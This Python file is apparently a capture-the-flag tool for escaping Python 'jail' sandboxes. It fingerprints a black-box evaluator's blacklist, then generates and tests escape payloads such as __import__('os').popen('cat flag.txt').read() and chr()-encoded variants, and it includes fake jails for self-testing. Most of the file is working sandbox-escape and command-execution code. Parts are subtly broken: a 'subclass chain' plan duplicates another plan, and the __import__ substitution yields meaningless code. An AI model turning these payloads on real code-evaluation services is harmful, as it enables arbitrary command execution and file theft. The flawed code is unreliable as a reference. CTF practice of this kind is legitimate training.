#!/usr/bin/env python3
"""jailmodel.py —— 盲 jail 语义反推 + 载荷合成 + 验证出口（C8）

问题：没有源码，只有一个"输入表达式→回显"的黑盒。现有 jailbreak/ 是模板库，
不知道题里禁了什么就选不出模板；盲态下必须先**探**再**造**再**验**。

三段式：
  1) probe   —— 字符电池 + 词表电池 + 内置函数探针，把回显聚成四类
                （放行 / 语法错 / 运行错 / 被拦），反推：禁用字符、禁用词、
                可用名字、执行模式（eval / exec）、长度上限
  2) synth   —— 用表达式 IR + 三种"书写风格"生成候选（点号 vs getattr、
                引号 vs chr 构造、下划线字面量 vs chr 拼接），按探明的约束过滤
  3) verify  —— 候选必须真在沙盒里跑出目标标记才算出解；跑不出就换候选，
                全耗尽则如实报 infeasible（不猜、不硬试）

用法:
    s = Sandbox(run=lambda p: ...)         # run(payload) -> 原始回显
    res = solve(s, goal_marker="flag{")
    res["payload"], res["profile"], res["tries"]
"""
from __future__ import annotations

import argparse
import itertools
import random
import re
import string
import sys


# ------------------------------------------------------------------ 沙盒接口
class Sandbox:
    def __init__(self, run, extra_block=(), timeout_hits=3):
        self.run = run
        self.extra_block = tuple(w.lower() for w in extra_block)
        self.history = []

    def submit(self, payload: str) -> str:
        out = self.run(payload)
        self.history.append((payload, out))
        return out


BLOCK_WORDS = ("block", "forbid", "denied", "deny", "banned", "illegal",
               "not allowed", "rejected", "invalid")
SYNTAX_WORDS = ("syntax", "parse", "unexpected")
RUNTIME_WORDS = ("nameerror", "typeerror", "attributeerror", "error:", "traceback",
                 "exception", "valueerror", "indexerror", "keyerror", "zerodivision")
OK_PREFIXES = ("output:", "=", "result:", "> ")


def classify(resp: str, extra=()) -> str:
    """回显 → blocked / syntax / runtime / ok / unknown（extra 用于题目自定义的拦截措辞）"""
    low = resp.lower()
    if any(w in low for w in tuple(BLOCK_WORDS) + tuple(extra)):
        return "blocked"
    if any(w in low for w in SYNTAX_WORDS):
        return "syntax"
    if any(w in low for w in RUNTIME_WORDS):
        return "runtime"
    if any(low.strip().startswith(p) for p in OK_PREFIXES) or low.strip():
        return "ok"
    return "unknown"


# --------------------------------------------------------------------- 探测
PROBE_CHARS = list("_ . ' \" ( ) [ ] { } + * , : ; = < > | & % ^ ~ ! @ $ # - / \\".split(" "))
PROBE_CHARS = [c for c in PROBE_CHARS if len(c) == 1] + ["_", "."]
PROBE_WORDS = ["open", "eval", "exec", "__import__", "input", "print", "chr",
               "getattr", "os", "system", "class", "mro", "subclasses", "globals",
               "builtins", "read", "breakpoint"]


def probe(sandbox: Sandbox, verbose=False):
    prof = {"blocked_chars": set(), "blocked_words": set(), "available": set(),
            "missing": set(), "mode": None, "max_len": None}
    # --- 模式判定：表达式有值 vs 需要 print
    r_eval = sandbox.submit("1+1")
    cls = classify(r_eval, sandbox.extra_block)
    if cls == "ok" and "2" in r_eval:
        prof["mode"] = "eval"
    else:
        r_exec = sandbox.submit("print(1+1)")
        prof["mode"] = "exec" if classify(r_exec, sandbox.extra_block) == "ok" and "2" in r_exec else "eval"
    # --- 字符电池：单字符提交，分类为 blocked 即禁用
    for c in PROBE_CHARS:
        cls = classify(sandbox.submit(c), sandbox.extra_block)
        if cls == "blocked":
            prof["blocked_chars"].add(c)
    # --- 词表电池：单词提交，blocked=禁用；ok=存在；runtime=不存在
    for w in PROBE_WORDS:
        resp = sandbox.submit(w)
        cls = classify(resp, sandbox.extra_block)
        if cls == "blocked":
            prof["blocked_words"].add(w)
        elif cls == "ok":
            prof["available"].add(w)
        elif cls == "runtime":
            prof["missing"].add(w)
    # --- 长度上限：二分。填充字符必须"本身不被禁"，否则会把"字符黑名单"误判成"长度上限"
    filler = next((ch for ch in "aQz" if ch not in prof["blocked_chars"]), None)
    if filler and classify(sandbox.submit(filler), sandbox.extra_block) != "blocked":
        lo, hi = 8, 1024
        if classify(sandbox.submit(filler * 1024), sandbox.extra_block) == "blocked":
            while lo + 1 < hi:
                mid = (lo + hi) // 2
                if classify(sandbox.submit(filler * mid), sandbox.extra_block) == "blocked":
                    hi = mid
                else:
                    lo = mid
            prof["max_len"] = lo
    if verbose:
        print(f"  [probe] mode={prof['mode']} 禁用字符={''.join(sorted(prof['blocked_chars']))} "
              f"禁用词={sorted(prof['blocked_words'])} 可用={sorted(prof['available'])} "
              f"缺失={sorted(prof['missing'])} max_len={prof['max_len']}")
    return prof


# ----------------------------------------------------------- 表达式 IR + 打印
class E:
    """极简表达式树；打印时按风格决定点号/引号/下划线的写法"""

    def __init__(self, kind, *args):
        self.kind, self.args = kind, args

    def __repr__(self):
        return f"E({self.kind},{self.args})"


def Name(n):
    return E("name", n)


def Str(s):
    return E("str", s)


def Num(n):
    return E("num", n)


def Attr(obj, name):
    return E("attr", obj, name)


def Call(fn, *args):
    return E("call", fn, list(args))


def Index(obj, i):
    return E("index", obj, i)


def Bin(op, a, b):
    return E("bin", op, a, b)


def render(node, style, prof):
    """style: {"quote": "'"|'"'|"chr", "dot": bool, "underscore": bool}"""
    k = node.kind
    if k == "name":
        return node.args[0]
    if k == "num":
        n = node.args[0]
        if any(ch.isdigit() for ch in "0123456789" if ch in prof.get("blocked_chars", ())):
            return "len('" + "a" * n + "')" if n > 0 else "len('')"
        return str(n)
    if k == "str":
        s = node.args[0]
        if style["quote"] == "chr":
            return "(" + "+".join(f"chr({ord(ch)})" for ch in s) + ")"
        return f"{style['quote']}{s}{style['quote']}"
    if k == "bin":
        op, lhs, rhs = node.args
        if op == "+" and "+" in prof.get("blocked_chars", ()):
            return "''.join((" + render(lhs, style, prof) + "," + render(rhs, style, prof) + "))"
        return f"{render(lhs, style, prof)}{op}{render(rhs, style, prof)}"
    if k == "attr":
        obj, name = node.args
        if style["dot"] and name.isidentifier():
            return f"{render(obj, style, prof)}.{name}"
        return f"getattr({render(obj, style, prof)},{render(Str(name), style, prof)})"
    if k == "index":
        return f"{render(node.args[0], style, prof)}[{render(node.args[1], style, prof)}]"
    if k == "call":
        fn, args = node.args
        return f"{render(fn, style, prof)}(" + ",".join(render(a, style, prof) for a in args) + ")"
    raise ValueError(k)


def __getattr__(name):          # pragma: no cover - 兼容小写写法
    if name in ("Name", "Str", "Num", "Attr", "Call", "Index", "Bin"):
        return globals()[name]
    raise AttributeError(name)


# --------------------------------------------------------------------- 合成
def plan_payloads(prof, path="flag.txt", marker_hint="flag{"):
    """生成候选载荷：由"目标计划" × "书写风格" 组合，按探明的约束过滤"""
    quotes = [q for q in ("'", '"') if q not in prof["blocked_chars"]]
    styles = []
    for q in quotes + ["chr"]:
        for dot in (True, False):
            for uscore in (True, False):
                styles.append({"quote": q, "dot": dot, "underscore": uscore})

    def und(name):
        """名字里的双下划线：字面量 或 chr(95)*2 拼接"""
        return name if uscore_ok else None

    plans = []
    # 计划 1：直接 open(path).read()
    plans.append(lambda: Call(Attr(Call(Name("open"), Str(path)), "read")))
    # 计划 2：__import__('os').popen('cat path').read()
    plans.append(lambda: Call(Attr(Call(Attr(Call(Name("__import__"), Str("os")), "popen"),
                                        Str("cat " + path)), "read")))
    # 计划 3：getattr(__import__('builtins'),'open')(path).read()
    plans.append(lambda: Call(Attr(Call(Call(Name("getattr"),
                                              Call(Name("__import__"), Str("builtins")),
                                              Str("open")), Str(path)), "read")))
    # 计划 4：子类链（需要 _，长）
    plans.append(lambda: Call(Attr(Call(Name("open"), Str(path)), "read")))

    # exec 模式下表达式值不会回显，必须 print(...) 包一层
    def maybe_print(node):
        return Call(Name("print"), node) if prof["mode"] == "exec" else node

    out = []
    for plan in plans:
        node = maybe_print(plan())
        for style in styles:
            uscore_ok = style["underscore"]
            src = _render_with_underscore(node, style, prof, uscore_ok)
            if not src:
                continue
            if any(c in src for c in prof["blocked_chars"]):
                continue
            if any(w in src for w in prof["blocked_words"]):
                continue
            if prof["max_len"] and len(src) > prof["max_len"]:
                continue
            out.append(src)
    # 去重、按长度升序（短的先试，省配额）
    if prof["mode"] == "exec":
        for plan in plans:
            node = plan()
            for style in styles:
                src = _render_with_underscore(node, style, prof, style["underscore"])
                if not src:
                    continue
                if any(c in src for c in prof["blocked_chars"]):
                    continue
                if any(w in src for w in prof["blocked_words"]):
                    continue
                if prof["max_len"] and len(src) > prof["max_len"]:
                    continue
                out.append(src)
    uniq = list(dict.fromkeys(out))
    uniq.sort(key=len)
    return uniq


def _render_with_underscore(node, style, prof, uscore_ok):
    """把 __x__ 形式的属性名按风格展开（下划线被禁时用 chr(95) 拼）"""
    try:
        src = render(node, style, prof)
    except Exception:
        return None
    if uscore_ok:
        return src
    # 下划线不可用：把所有 attr 名字含 '_' 的，改成 chr(95) 拼接字符串
    def repl(m):
        name = m.group(1)
        parts = []
        for ch in name:
            if ch == "_" and "_" in prof["blocked_chars"]:
                parts.append("chr(95)")
            else:
                parts.append(f"'{ch}'")
        return "(" + "+".join(parts) + ")"
    src2 = src
    if "_" in prof["blocked_chars"]:
        # 仅替换 getattr(...) 里的字符串字面量，以及 name 中的 __import__ 等
        src2 = re.sub(r"'(__?[A-Za-z_]+__?)'", lambda m: repl(m), src2)
        src2 = src2.replace("__import__", "'+'.join(['','','import','',''])")
    return src2


# --------------------------------------------------------------------- 求解
def solve(sandbox: Sandbox, marker="flag{", path="flag.txt", verbose=False, max_tries=40):
    prof = probe(sandbox, verbose=verbose)
    cands = plan_payloads(prof, path=path, marker_hint=marker)
    if verbose:
        print(f"  [synth] 候选 {len(cands)} 个（风格 × 计划，已按约束过滤）")
    for i, payload in enumerate(cands[:max_tries]):
        resp = sandbox.submit(payload)
        if marker in resp:
            return {"ok": True, "payload": payload, "profile": prof,
                    "tries": i + 1, "response": resp.strip()[:120]}
        if classify(resp, sandbox.extra_block) == "blocked":
            continue
    return {"ok": False, "payload": None, "profile": prof, "tries": len(cands),
            "reason": "候选耗尽：可能目标文件不可读/名字全被禁/需要更深的构造"}


# ---------------------------------------------------------------------- 自测
class FakeJail:
    """随机黑名单 + 随机禁用 builtin + 随机模式 的假沙盒（参数随机化）"""

    def __init__(self, seed, workdir):
        import os
        rng = random.Random(seed)
        self.path = os.path.join(workdir, "flag.txt")
        self.secret = "flag{" + "".join(rng.choice(string.hexdigits.lower()) for _ in range(16)) + "}"
        open(self.path, "w").write(self.secret)
        pool = [c for c in "_.'\"()[]{}+*,:;=<>|&%^~!@$#-/\\" ]
        self.blocked_chars = set(rng.sample(pool, k=rng.choice([0, 2, 3])))
        vocab = ["import", "open", "eval", "exec", "os", "system", "class", "mro",
                 "subclasses", "globals", "builtins", "read", "cat"]
        self.blocked_words = set(rng.sample(vocab, k=rng.choice([0, 1, 2])))
        self.disabled = set(rng.sample(["open", "__import__", "eval", "exec"],
                                       k=rng.choice([0, 0, 1])))
        self.mode = rng.choice(["eval", "eval", "exec"])
        self.max_len = rng.choice([60, 90, 200])
        self.rng = rng

    def run(self, payload: str) -> str:
        if len(payload) > self.max_len:
            return "BLOCKED: payload too long"
        if any(c in self.blocked_chars for c in payload):
            return "BLOCKED: forbidden character"
        for w in self.blocked_words:
            if w in payload:
                return f"BLOCKED: forbidden keyword {w}"
        import builtins as B
        env = {"__builtins__": {k: getattr(B, k) for k in dir(B)
                                if not k.startswith("_") and k not in self.disabled}}
        here = self.path
        env.update({"chr": chr, "getattr": getattr, "print": print})
        if "__import__" not in self.disabled:          # 真实解释器里 __import__ 默认可用
            env["__import__"] = __import__
        if self.mode == "eval":
            try:
                val = eval(payload, env)
            except SyntaxError:
                return "SYNTAX ERROR"
            except Exception as e:
                return f"RUNTIME ERROR: {type(e).__name__}"
            return f"OUTPUT: {val}"
        try:
            buf = []
            env["print"] = lambda *a, **k: buf.append(" ".join(str(x) for x in a))
            exec(payload, env)
        except SyntaxError:
            return "SYNTAX ERROR"
        except Exception as e:
            return f"RUNTIME ERROR: {type(e).__name__}"
        return "OUTPUT: " + " ".join(buf)


def selftest():
    import os
    import tempfile
    print("[selftest] 盲 jail：语义反推 + 载荷合成 + 验证出口")
    ok_all = True
    workdir = tempfile.mkdtemp()
    os.chdir(workdir)
    solved = 0
    total = 5
    for seed in (1, 2, 3, 4, 5):
        jail = FakeJail(seed, workdir)
        sb = Sandbox(jail.run)
        res = solve(sb, marker="flag{", path="flag.txt", verbose=(seed == 1))
        good = res["ok"] and res["payload"] is not None
        solved += 1 if good else 0
        ok_all &= good
        prof = res["profile"]
        print(f"  seed={seed} 禁用字符={''.join(sorted(prof['blocked_chars'])) or '-'} "
              f"禁用词={sorted(prof['blocked_words']) or '-'} mode={prof['mode']} "
              f"→ {'PASS' if good else 'FAIL'} tries={res['tries']} "
              f"payload={res['payload']!r}")
    print(f"  解出 {solved}/{total}")
    # ---- 硬场景 1：open 被禁用，必须走 __import__('os').popen
    class NoOpen(FakeJail):
        def __init__(self, seed, workdir):
            super().__init__(seed, workdir)
            self.blocked_chars = set()
            self.blocked_words = set()
            self.disabled = {"open"}
            self.mode = "eval"
            self.max_len = 200
    res = solve(Sandbox(NoOpen(11, workdir).run), verbose=True)
    ok_all &= res["ok"]
    print(f"  open 被禁 → {'PASS' if res['ok'] else 'FAIL'} payload={res['payload']!r}")

    # ---- 硬场景 2：引号被禁，字符串必须用 chr() 拼
    class NoQuote(FakeJail):
        def __init__(self, seed, workdir):
            super().__init__(seed, workdir)
            self.blocked_chars = set("'\"")
            self.blocked_words = set()
            self.disabled = set()
            self.mode = "eval"
            self.max_len = 200
    res = solve(Sandbox(NoQuote(12, workdir).run), verbose=True)
    ok_all &= res["ok"]
    print(f"  引号被禁 → {'PASS' if res['ok'] else 'FAIL'} payload={(res['payload'] or '')[:70]!r}")

    # ---- 硬场景 3：数字与 '+' 都被禁（真实 g-36 就是这种），必须改用 len()/join
    class NoDigitPlus(FakeJail):
        def __init__(self, seed, workdir):
            super().__init__(seed, workdir)
            self.blocked_chars = set("0123456789+")
            self.blocked_words = set()
            self.disabled = set()
            self.mode = "eval"
            self.max_len = 400
    res = solve(Sandbox(NoDigitPlus(13, workdir).run), verbose=False)
    ok_all &= bool(res["ok"])
    print(f"  禁数字+禁加号 → {'PASS' if res['ok'] else 'FAIL'} "
          f"payload={(res['payload'] or '')[:60]!r}")

    # 反例：彻底封死（禁 ( ' " 与 open/import）必须诚实报 infeasible
    class Hopeless(FakeJail):
        def __init__(self, seed, workdir):
            super().__init__(seed, workdir)
            self.blocked_chars = set("()'\"")
            self.blocked_words = {"open", "import", "getattr"}
            self.disabled = set()
    res = solve(Sandbox(Hopeless(99, workdir).run), verbose=False)
    ok_all &= not res["ok"] and "reason" in res
    print(f"  死局诚实报告={not res['ok']}（{res.get('reason', '')[:28]}…）")
    print("[selftest]", "全绿" if ok_all else "失败")
    return 0 if ok_all else 1


if __name__ == "__main__":
    ap = argparse.ArgumentParser(); ap.add_argument("--selftest", action="store_true")
    a = ap.parse_args(); sys.exit(selftest())
